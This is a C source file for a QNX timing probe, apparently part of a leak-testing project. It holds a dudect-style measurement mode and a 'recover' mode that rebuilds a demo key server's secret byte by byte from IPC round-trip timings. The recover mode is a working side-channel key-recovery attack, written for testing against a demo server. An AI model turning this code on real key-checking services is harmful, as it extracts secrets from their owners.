/* Timing probe for qnx_timing_leak (runs on the QNX target).
 *
 *   probe test N HEX32      dudect test: class 0 = the known test key HEX32, class 1 = random
 *                           keys. Prints "class,cycles" lines (CSV) for the host analyzer.
 *   probe recover REPS      impact proof against the DEMO server: rebuilds its key byte by byte.
 *
 * Measures the full MsgSend round trip with ClockCycles(). Pins itself to CPU 0 and asks for
 * a fixed FIFO priority so the scheduler adds as little noise as possible.
 * Talks only to the local server "qtl_keyserver" (name_open): no network code.
 */
#include <inttypes.h>
#include <pthread.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/dispatch.h>
#include <sys/neutrino.h>
#include <sys/syspage.h>
#include "qtl_proto.h"

int qtl_parse_hex(const char *s, uint8_t out[QTL_KEYLEN]) {
    if (strlen(s) != 2 * QTL_KEYLEN) return -1;
    for (int i = 0; i < QTL_KEYLEN; i++) {
        unsigned v;
        if (sscanf(s + 2 * i, "%2x", &v) != 1) return -1;
        out[i] = (uint8_t)v;
    }
    return 0;
}

static int coid = -1;

static uint64_t measure(const uint8_t key[QTL_KEYLEN]) {
    qtl_check_t msg;
    int32_t ok = 0;
    memset(&msg, 0, sizeof msg);
    msg.type = QTL_CHECK;
    memcpy(msg.key, key, QTL_KEYLEN);
    uint64_t t0 = ClockCycles();
    MsgSend(coid, &msg, sizeof msg, &ok, sizeof ok);
    return ClockCycles() - t0;
}

static int cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static void quiet_cpu(void) {
    struct sched_param sp;
    memset(&sp, 0, sizeof sp);
    sp.sched_priority = 20;
    if (pthread_setschedparam(pthread_self(), SCHED_FIFO, &sp) != 0)
        fprintf(stderr, "# note: could not raise priority (run as root for cleaner data)\n");
    if (ThreadCtl(_NTO_TCTL_RUNMASK, (void *)(uintptr_t)1) == -1)
        fprintf(stderr, "# note: could not pin to CPU 0\n");
}

int main(int argc, char **argv) {
    if (argc < 3) {
        fprintf(stderr, "usage: probe test N HEX32 | probe recover REPS\n");
        return 2;
    }
    coid = name_open(QTL_NAME, 0);
    if (coid == -1) {
        perror("name_open " QTL_NAME);
        return 1;
    }
    quiet_cpu();
    srand((unsigned)ClockCycles());
    printf("# cycles_per_sec=%" PRIu64 "\n", SYSPAGE_ENTRY(qtime)->cycles_per_sec);

    if (strcmp(argv[1], "test") == 0 && argc == 4) {
        long n = strtol(argv[2], NULL, 10);
        uint8_t fixed[QTL_KEYLEN], rnd[QTL_KEYLEN];
        if (n < 100 || n > 10000000 || qtl_parse_hex(argv[3], fixed) != 0) {
            fprintf(stderr, "N must be 100..10000000 and HEX32 32 hex digits\n");
            return 2;
        }
        for (int w = 0; w < 1000; w++) measure(fixed); /* warm caches */
        for (long i = 0; i < n; i++) {
            int c = rand() & 1;
            if (c) for (int j = 0; j < QTL_KEYLEN; j++) rnd[j] = (uint8_t)rand();
            printf("%d,%" PRIu64 "\n", c, measure(c ? rnd : fixed));
        }
    } else if (strcmp(argv[1], "recover") == 0) {
        long reps = strtol(argv[2], NULL, 10);
        if (reps < 5 || reps > 1001) {
            fprintf(stderr, "REPS must be 5..1001\n");
            return 2;
        }
        uint64_t *t = malloc(sizeof(uint64_t) * (size_t)reps);
        uint8_t guess[QTL_KEYLEN] = {0};
        if (t == NULL) return 1;
        for (int pos = 0; pos < QTL_KEYLEN; pos++) {
            uint64_t best = 0, second = 0;
            int best_g = 0;
            for (int g = 0; g < 256; g++) {
                guess[pos] = (uint8_t)g;
                for (long r = 0; r < reps; r++) t[r] = measure(guess);
                qsort(t, (size_t)reps, sizeof t[0], cmp_u64);
                uint64_t med = t[reps / 2];
                if (med > best) { second = best; best = med; best_g = g; }
                else if (med > second) second = med;
            }
            guess[pos] = (uint8_t)best_g;
            printf("# byte %2d = %02x  margin %" PRIu64 " cycles\n", pos, best_g, best - second);
            fflush(stdout);
        }
        printf("recovered=");
        for (int i = 0; i < QTL_KEYLEN; i++) printf("%02x", guess[i]);
        printf("\n");
        free(t);
    } else {
        fprintf(stderr, "unknown command\n");
        return 2;
    }
    name_close(coid);
    return 0;
}
